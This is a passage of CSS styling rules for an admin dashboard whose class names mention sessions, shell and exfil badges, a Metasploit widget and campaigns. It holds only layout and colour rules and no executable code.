  .rm-cap { color: var(--text-2); min-width: 200px; }
  .rm-role { min-width: 80px; }
  .rm-cell { text-align: center; font-family: var(--mono); font-size: 0.7rem; }
  .rm-yes { color: var(--green); }
  .rm-no { color: var(--text-3); }

  /* Heatmap drill-down */
  .heatmap-hint { font-size: 0.72rem; color: var(--text-3); margin: 4px 0 0; }
  .heatmap-drill { margin-top: 1rem; border: 1px solid var(--border); border-radius: 4px; border-left: 3px solid var(--accent); }
  .heatmap-drill-header { display: flex; align-items: center; justify-content: space-between; padding: 8px 12px; border-bottom: 1px solid var(--border); background: rgba(255,255,255,0.02); }
  .heatmap-drill-title { font-family: var(--mono); font-size: 0.72rem; font-weight: 600; color: var(--text); }
  .heatmap-drill-wrap { overflow-x: auto; }
  .heatmap-drill-table { width: 100%; border-collapse: collapse; font-size: 0.73rem; }
  .heatmap-drill-table thead th { font-family: var(--mono); font-size: 0.6rem; letter-spacing: 0.1em; color: var(--text-3); padding: 6px 10px; border-bottom: 1px solid var(--border); text-align: left; white-space: nowrap; }
  .heatmap-drill-table tbody td { padding: 5px 10px; border-bottom: 1px solid rgba(255,255,255,0.04); }
  .heatmap-drill-table tbody tr:hover td { background: rgba(255,255,255,0.03); }
  .hm-drill-ts { color: var(--text-3); white-space: nowrap; }
  .hm-drill-user { color: var(--accent); cursor: pointer; }
  .hm-drill-user:hover { text-decoration: underline; }
  .hm-drill-action { color: var(--text); }
  .hm-drill-sid, .hm-drill-ip { color: var(--text-3); }
  .hm-drill-detail { color: var(--text-3); max-width: 200px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }

  /* Generic filter controls */
  .filter-select, .filter-input { background: var(--bg-2) !important; border: 1px solid var(--border) !important; border-radius: 4px !important; color: var(--text) !important; font-family: var(--mono) !important; font-size: 0.75rem !important; padding: 4px 8px !important; outline: none !important; }
  .filter-select:focus, .filter-input:focus { border-color: var(--accent) !important; }
  .filter-input::placeholder { color: var(--text-3); }
  .filter-select option { background: #0a0e14; color: var(--text); }

  /* Sessions list */
  .sess-filter-row { display: flex; flex-wrap: wrap; gap: 6px; align-items: center; margin-bottom: 0.75rem; }
  .sess-filter-check { display: flex; align-items: center; gap: 4px; font-size: 0.75rem; color: var(--text-2); cursor: pointer; white-space: nowrap; }
  .sess-filter-check input[type="checkbox"] { accent-color: var(--accent); }
  .sess-list-wrap { overflow-x: auto; }
  .sess-list-table { width: 100%; border-collapse: collapse; font-size: 0.75rem; }
  .sess-list-table thead th { font-family: var(--mono); font-size: 0.6rem; letter-spacing: 0.1em; color: var(--text-3); padding: 5px 8px; border-bottom: 1px solid var(--border); text-align: left; white-space: nowrap; }
  .sess-list-table tbody td { padding: 5px 8px; border-bottom: 1px solid rgba(255,255,255,0.04); color: var(--text-2); }
  .sess-list-row:hover td { background: rgba(255,255,255,0.03); }
  .sess-hostname { color: var(--text); font-weight: 500; max-width: 140px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
  .sess-addr { color: var(--text-3); }
  .sess-ts { color: var(--text-3); white-space: nowrap; }
  .via-badge { font-family: var(--mono); font-size: 0.65rem; padding: 2px 6px; border-radius: 3px; background: rgba(255,255,255,0.06); color: var(--text-2); }
  .via-badge.via-http { color: #60a5fa; }
  .via-badge.via-shell { color: var(--green); }
  .via-badge.via-exfil { color: #f59e0b; }

  /* Audit nav badge */
  .live-unread-badge { display: inline-flex; align-items: center; justify-content: center; background: var(--accent); color: #fff; font-size: 9px; font-weight: 700; font-family: var(--mono); min-width: 15px; height: 15px; border-radius: 8px; padding: 0 3px; margin-left: 5px; line-height: 1; }

  /* Live ticker strip in audit section */
  .live-ticker-strip { display: flex; flex-wrap: wrap; gap: 0 12px; align-items: center; background: rgba(255,255,255,0.02); border: 1px solid rgba(255,255,255,0.06); border-left: 3px solid var(--accent); border-radius: 4px; padding: 6px 10px; margin-bottom: 1rem; font-size: 0.72rem; }
  .live-ticker-label { font-family: var(--mono); font-size: 0.58rem; font-weight: 700; letter-spacing: 0.12em; color: var(--accent); margin-right: 6px; flex-shrink: 0; }
  .live-tick-item { display: flex; align-items: center; gap: 5px; white-space: nowrap; }
  .live-tick-dot { width: 5px; height: 5px; border-radius: 50%; background: var(--green); flex-shrink: 0; animation: tick-pulse 1.5s ease-in-out infinite; }
@keyframes tick-pulse { 0%,100% { opacity:1 } 50% { opacity:0.3 } }
  .live-tick-time { color: var(--text-3); font-family: var(--mono); font-size: 0.65rem; }
  .live-tick-action { color: var(--text-2); font-family: var(--mono); }
  .live-tick-who { color: var(--text-3); }

  /* Toast notifications */
  .toast-container { position: fixed; top: 64px; right: 16px; z-index: 9999; display: flex; flex-direction: column; gap: 8px; pointer-events: none; }
  .admin-toast { display: flex; align-items: center; gap: 8px; padding: 9px 12px; border-radius: 5px; font-size: 0.8rem; font-family: var(--mono); border: 1px solid transparent; min-width: 260px; max-width: 380px; pointer-events: all; animation: toast-in 0.2s ease; }
@keyframes toast-in { from { opacity:0; transform:translateX(20px) } to { opacity:1; transform:none } }
  .admin-toast-danger { background: rgba(220,38,38,0.18); border-color: rgba(220,38,38,0.5); color: #fca5a5; }
  .admin-toast-warn { background: rgba(251,191,36,0.12); border-color: rgba(251,191,36,0.4); color: #fbbf24; }
  .admin-toast-info { background: rgba(96,165,250,0.12); border-color: rgba(96,165,250,0.35); color: #93c5fd; }
  .toast-msg { flex: 1; }
  .toast-close { background: none; border: none; color: inherit; opacity: 0.6; cursor: pointer; font-size: 1rem; padding: 0; line-height: 1; flex-shrink: 0; }
  .toast-close:hover { opacity: 1; }

  /* ── Spokes ── */
  .spokes-table { width: 100%; border-collapse: collapse; font-size: 0.75rem; }
  .spokes-table th { text-align: left; padding: 5px 10px; color: var(--text-3); font-size: 0.65rem; letter-spacing: 0.08em; border-bottom: 1px solid var(--border); }
  .spokes-row td { padding: 7px 10px; border-bottom: 1px solid var(--border-faint, #1e1e1e); }
  .spokes-row:hover td { background: var(--bg-2); }
  .spokes-id { font-family: var(--mono); font-weight: 600; }
  .spokes-url { font-family: var(--mono); font-size: 0.68rem; color: var(--text-3); }
  .spokes-sessions { font-variant-numeric: tabular-nums; }
  .spokes-ts { font-size: 0.68rem; color: var(--text-3); }
  .spokes-status-pill { padding: 1px 7px; border-radius: 4px; font-size: 0.62rem; font-weight: 600; text-transform: uppercase; letter-spacing: 0.06em; }
  .spokes-pill-online { background: rgba(16,185,129,0.15); color: #10b981; border: 1px solid rgba(16,185,129,0.3); }
  .spokes-pill-offline { background: rgba(107,114,128,0.12); color: #6b7280; border: 1px solid rgba(107,114,128,0.25); }
  .spokes-pill-pending { background: rgba(99,102,241,0.12); color: #818cf8; border: 1px solid rgba(99,102,241,0.25); }
  .spoke-drain-badge { margin-left: 6px; padding: 1px 5px; border-radius: 3px; font-size: 0.58rem; font-weight: 700; letter-spacing: 0.07em; background: rgba(245,158,11,0.15); color: #f59e0b; border: 1px solid rgba(245,158,11,0.3); }
  .spokes-actions { display: flex; gap: 5px; align-items: center; white-space: nowrap; }
  .tbtn-danger { color: var(--red, #ef4444) !important; }
  .tbtn-danger:not(:disabled):hover { background: rgba(239,68,68,0.12) !important; }
  .spoke-expand-caret { font-size: 0.6rem; margin-right: 5px; color: var(--text-3); }
  .spoke-detail-row td { padding: 0; background: var(--bg-2); border-bottom: 1px solid var(--border); }
  .spoke-detail-panel { padding: 12px 16px 14px; }
  .spoke-health-grid { display: flex; gap: 28px; flex-wrap: wrap; align-items: flex-start; }
  .spoke-health-item { display: flex; flex-direction: column; gap: 4px; min-width: 80px; }
  .spoke-health-label { font-family: var(--mono); font-size: 0.6rem; letter-spacing: 0.09em; color: var(--text-3); text-transform: uppercase; }
  .spoke-health-val { font-size: 0.88rem; font-weight: 600; color: var(--text); }
  .spoke-bar-track { height: 3px; border-radius: 2px; background: var(--border); width: 80px; overflow: hidden; }
  .spoke-bar-fill { height: 100%; border-radius: 2px; transition: width 0.3s; }
  .spoke-detail-offline { font-size: 0.65rem; color: var(--text-3); margin: 8px 0 0; font-style: italic; }
  .wiz-dialog { background: var(--bg); border: 1px solid var(--border); border-radius: 8px; padding: 24px 28px; max-width: 540px; width: 100%; display: flex; flex-direction: column; gap: 14px; }
  .wiz-fields { display: flex; flex-direction: column; gap: 10px; }
  .wiz-field { display: flex; flex-direction: column; gap: 5px; }
  .wiz-field label { font-family: var(--mono); font-size: 0.68rem; letter-spacing: 0.07em; color: var(--text-3); text-transform: uppercase; }
  .wiz-req { color: var(--red, #ef4444); }
  .wiz-opt { color: var(--text-3); font-size: 0.62rem; }
  .wiz-error { color: var(--red, #ef4444); font-size: 0.72rem; margin: 0; }
  .wiz-warn { color: #f59e0b; font-size: 0.72rem; margin: 0; }
  .wiz-code { font-family: var(--mono); background: var(--bg-2); padding: 1px 5px; border-radius: 3px; font-size: 0.85em; }
  .wiz-config { font-family: var(--mono); font-size: 0.72rem; background: var(--bg-2); border: 1px solid var(--border); border-radius: 5px; padding: 12px 14px; white-space: pre; overflow-x: auto; line-height: 1.6; margin: 0; }

  /* ── MSF admin widget ── */
  .msf-admin-grid { display: flex; gap: 1.5rem; flex-wrap: wrap; }
  .msf-admin-col { flex: 1; min-width: 220px; }
  .msf-status-row { display: flex; align-items: center; gap: 0.6rem; margin-bottom: 0.35rem; font-family: var(--mono); font-size: 0.7rem; }
  .msf-label { color: var(--text-3); min-width: 75px; }
  .msf-val { color: var(--text); }
  .msf-update-badge { color: var(--yellow); font-weight: 700; }
  .msf-action-msg { font-family: var(--mono); font-size: 0.68rem; color: var(--text-2); margin: 0.35rem 0 0; }
  .msf-cfg-input { font-family: var(--mono); font-size: 0.7rem; background: var(--bg); border: 1px solid var(--border); border-radius: 4px; color: var(--text); padding: 3px 8px; flex: 1; }

  /* ── Campaign stats grid ── */
  .campaign-stats-grid { display: flex; gap: 1rem; flex-wrap: wrap; margin-bottom: 0.75rem; }
  .csg-item { display: flex; flex-direction: column; align-items: center; background: var(--bg-2); border: 1px solid var(--border); border-radius: 6px; padding: 0.45rem 0.9rem; min-width: 80px; }
  .csg-val { font-family: var(--mono); font-size: 1rem; font-weight: 700; color: var(--accent); }
  .csg-label { font-family: var(--mono); font-size: 0.58rem; color: var(--text-3); letter-spacing: 0.08em; margin-top: 2px; }

  /* ── Build check-in expand ── */
  .build-row-expanded td { background: var(--accent-dim) !important; }
  .build-expand-row td { padding: 0; border-bottom: 1px solid var(--border); }
  .build-expand { padding: 0.75rem 1rem; background: var(--bg-2); }
  .build-expand-grid { display: flex; flex-wrap: wrap; gap: 0.5rem 2rem; }
  .be-item { display: flex; flex-direction: column; gap: 2px; min-width: 160px; }
  .be-label { font-family: var(--mono); font-size: 0.6rem; font-weight: 700; color: var(--text-3); letter-spacing: 0.08em; text-transform: uppercase; }
  .be-val { font-size: 0.72rem; color: var(--text); word-break: break-all; }

  /* ── Map clusters ── */
  .map-cluster { width: 32px; height: 32px; border-radius: 50%; display: flex; align-items: center; justify-content: center; font-family: var(--mono); font-size: 0.65rem; font-weight: 700; border: 2px solid; cursor: pointer; user-select: none; }
  .map-cluster-sess { background: rgba(52,211,153,0.22); color: #34d399; border-color: #34d399; }
  .map-cluster-login { background: rgba(251,191,36,0.22); color: #fbbf24; border-color: #fbbf24; }

  /* ── Build-policy sub-tabs ── */
  .bp-tab-nav { display: flex; gap: 2px; padding: 0 0 1rem 0; border-bottom: 1px solid var(--border); margin-bottom: 0.5rem; }
  .bp-tab-btn { font-family: var(--mono); font-size: 0.68rem; font-weight: 600; letter-spacing: 0.07em; padding: 0.3rem 0.9rem; border: 1px solid var(--border); border-radius: 4px; background: transparent; color: var(--text-2); cursor: pointer; transition: color 0.1s, background 0.1s, border-color 0.1s; }
  .bp-tab-btn:hover { color: var(--text); border-color: var(--text-3); background: var(--bg-2); }
  .bp-tab-btn.active { color: var(--accent); border-color: var(--accent); background: var(--accent-dim); }

  /* Backup verify result */
  .backup-verify-result { font-size: 0.7rem; font-family: var(--mono); margin-top: 4px; padding: 2px 6px; border-radius: 3px; }
  .bvr-ok { color: #86efac; background: rgba(34,197,94,0.1); }
  .bvr-err { color: #fca5a5; background: rgba(239,68,68,0.1); }

  /* Backup schedule */
  .sched-status-row { display: flex; gap: 20px; flex-wrap: wrap; margin-bottom: 14px; }
  .sched-stat { display: flex; flex-direction: column; gap: 3px; }
  .sched-stat-label { font-family: var(--mono); font-size: 0.62rem; letter-spacing: 0.08em; color: var(--text-3); }
  .sched-stat-val { font-size: 0.8rem; color: var(--text); }
  .sched-form { display: flex; align-items: center; gap: 8px; flex-wrap: wrap; }
  .sched-toggle { display: flex; align-items: center; gap: 6px; font-size: 0.8rem; cursor: pointer; }
  .sched-hint { font-size: 0.68rem; color: var(--text-3); margin: 6px 0 0; }
  .ret-form { display: flex; align-items: center; gap: 8px; flex-wrap: wrap; }
  .ret-label { font-family: var(--mono); font-size: 0.72rem; color: var(--text-2); }
  .ret-input { width: 68px; text-align: center; }
  .ret-sep { color: var(--text-3); }
  .ret-hint { font-size: 0.65rem; color: var(--text-3); }
  .rem-row { display: flex; align-items: center; gap: 10px; flex-wrap: wrap; margin-bottom: 12px; }
  .rem-fields { display: flex; flex-wrap: wrap; gap: 10px 20px; margin-bottom: 12px; }
  .rem-field { display: flex; flex-direction: column; gap: 4px; }
  .rem-field label { font-family: var(--mono); font-size: 0.62rem; letter-spacing: 0.07em; color: var(--text-3); text-transform: uppercase; }
  .rem-actions { display: flex; gap: 8px; }

  /* Alert thresholds */
  .at-list { display: flex; flex-direction: column; gap: 4px; margin-bottom: 12px; }
  .at-row { display: flex; align-items: center; gap: 10px; padding: 7px 10px; border-radius: 4px; background: rgba(255,255,255,0.03); border: 1px solid rgba(255,255,255,0.06); flex-wrap: wrap; }
  .at-row.at-disabled { opacity: 0.45; }
  .at-info { display: flex; flex-direction: column; gap: 2px; flex: 1; min-width: 0; }
  .at-label { font-size: 0.8rem; color: var(--text); font-weight: 600; }
  .at-cond { font-family: var(--mono); font-size: 0.7rem; color: var(--text-3); }
  .at-dur { color: var(--text-3); margin-left: 4px; }
  .at-state { display: flex; align-items: center; }
  .at-chip { font-family: var(--mono); font-size: 0.62rem; font-weight: 700; letter-spacing: 0.08em; padding: 2px 7px; border-radius: 3px; }
  .at-chip-ok { background: rgba(34,197,94,0.12); color: #86efac; }
  .at-chip-fire { background: rgba(239,68,68,0.15); color: #fca5a5; animation: at-pulse 1.2s ease-in-out infinite; }
  .at-chip-off { background: rgba(255,255,255,0.05); color: var(--text-3); }
@keyframes at-pulse { 0%,100% { opacity:1 } 50% { opacity:0.55 } }
  .at-actions { display: flex; gap: 5px; }
  .at-form { display: flex; align-items: center; gap: 6px; flex-wrap: wrap; margin-top: 10px; padding-top: 10px; border-top: 1px solid rgba(255,255,255,0.06); }

  /* Confirm modal */
  :global(.confirm-overlay) { position: fixed; inset: 0; z-index: 9999; background: rgba(0,0,0,0.65); backdrop-filter: blur(2px); display: flex; align-items: center; justify-content: center; }
  :global(.confirm-dialog) { background: var(--bg, #0d1117); border: 1px solid var(--border, rgba(255,255,255,0.12)); border-radius: 8px; padding: 1.5rem 1.75rem; max-width: 420px; width: 90%; box-shadow: 0 8px 40px rgba(0,0,0,0.6); }
  :global(.confirm-title) { margin: 0 0 0.6rem; font-family: var(--mono); font-size: 0.85rem; letter-spacing: 0.06em; color: var(--text); }
  :global(.confirm-msg) { margin: 0 0 1.25rem; font-size: 0.82rem; color: var(--text-2); line-height: 1.5; }
  :global(.confirm-actions) { display: flex; justify-content: flex-end; gap: 8px; }

  /* Drain banner */
  .drain-banner { background: rgba(245,158,11,0.12); border: 1px solid rgba(245,158,11,0.3); border-radius: 4px; padding: 6px 12px; margin-bottom: 0.5rem; font-family: var(--mono); font-size: 0.72rem; letter-spacing: 0.06em; color: #fcd34d; }

  /* Maintenance mode */
  .maint-banner { background: rgba(239,68,68,0.12); border: 1px solid rgba(239,68,68,0.35); border-radius: 4px; padding: 7px 14px; margin-bottom: 0.75rem; font-family: var(--mono); font-size: 0.72rem; letter-spacing: 0.06em; color: #f87171; }
  .maint-block { border: 1px solid var(--border); border-radius: 4px; padding: 10px 14px; margin-bottom: 10px; }
  .maint-block-on { border-color: rgba(239,68,68,0.4); background: rgba(239,68,68,0.05); }
  .maint-header { display: flex; align-items: center; justify-content: space-between; gap: 10px; }
  .maint-status { display: flex; align-items: center; gap: 8px; }
  .maint-label { font-family: var(--mono); font-size: 0.75rem; letter-spacing: 0.06em; font-weight: 600; }
  .maint-pill { font-family: var(--mono); font-size: 0.65rem; letter-spacing: 0.08em; padding: 2px 7px; border-radius: 10px; background: rgba(100,116,139,0.2); color: var(--text-2); }
  .maint-pill-on { background: rgba(239,68,68,0.2); color: #f87171; }
  .maint-msg-row { margin-top: 8px; display: flex; flex-direction: column; gap: 4px; }
  .maint-desc { margin: 6px 0 0; font-size: 0.7rem; color: var(--text-3); }
  .tbtn-sm { font-size: 0.65rem; padding: 3px 7px; }
  .archives-table { width: auto; min-width: 700px; border-collapse: collapse; }
  .archives-table th, .archives-table td { padding: 6px 12px; text-align: left; border-bottom: 1px solid var(--border); white-space: nowrap; }
  .archives-table th { color: var(--text-muted, #888); font-size: 0.7rem; letter-spacing: 0.05em; text-transform: uppercase; }
  .archives-table tr.dim { opacity: 0.45; }

</style>
